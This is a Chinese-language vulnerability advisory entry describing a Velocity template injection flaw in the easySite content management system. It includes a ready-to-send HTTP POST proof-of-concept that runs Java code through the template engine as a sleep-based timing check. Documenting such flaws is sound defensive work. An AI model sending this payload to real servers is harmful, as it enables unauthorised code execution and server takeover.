---
title: easySite内容管理系统前台模板注入漏洞
cve: ''
severity: 高危
type: 代码注入
vendor: ''
product: easySite
published: '2024-08-30'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/eb940551-b17d-4dba-9c6b-06a3071f00dc
biupoc_url: https://poc.biu.life/ti/SHguqNgAO5_SV-53a2c1BCvqd9_auxL98KJDYUvQwvRBjyLj0awaJpn1kTtyKiwz7DRnLS9IhoTVXvK6ynlDXLNCHPK0lvH02Tzp43E
references: []
---

# easySite内容管理系统前台模板注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/SHguqNgAO5_SV-53a2c1BCvqd9_auxL98KJDYUvQwvRBjyLj0awaJpn1kTtyKiwz7DRnLS9IhoTVXvK6ynlDXLNCHPK0lvH02Tzp43E) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：代码注入
- **影响产品**：easySite
- **收录日期**：2024-08-30
- **PoC 状态**：Public

## 描述

easySite内容管理系统是中科汇联公司开发完成的智能化、组件化、个性化、流程化、标准化和国际化的专业内容管理系统。该系统存在前台模板注入漏洞，攻击者可以根据该漏洞获取服务器权限。

## PoC

```http
POST /search/userbehavior/replication HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

pageId=f5261418ddc74f03b27e3590c531102b&q=hello&wt=velocity&v.template=custom&v.template.custom=%23set($x%3d'')+$x.class.forName('java.lang.Thread').sleep(2000)
```

独立文件：[`pocs/2024/2024_easysite内容管理系统前台模板注入漏洞.http`](../../pocs/2024/2024_easysite内容管理系统前台模板注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/eb940551-b17d-4dba-9c6b-06a3071f00dc
- 无
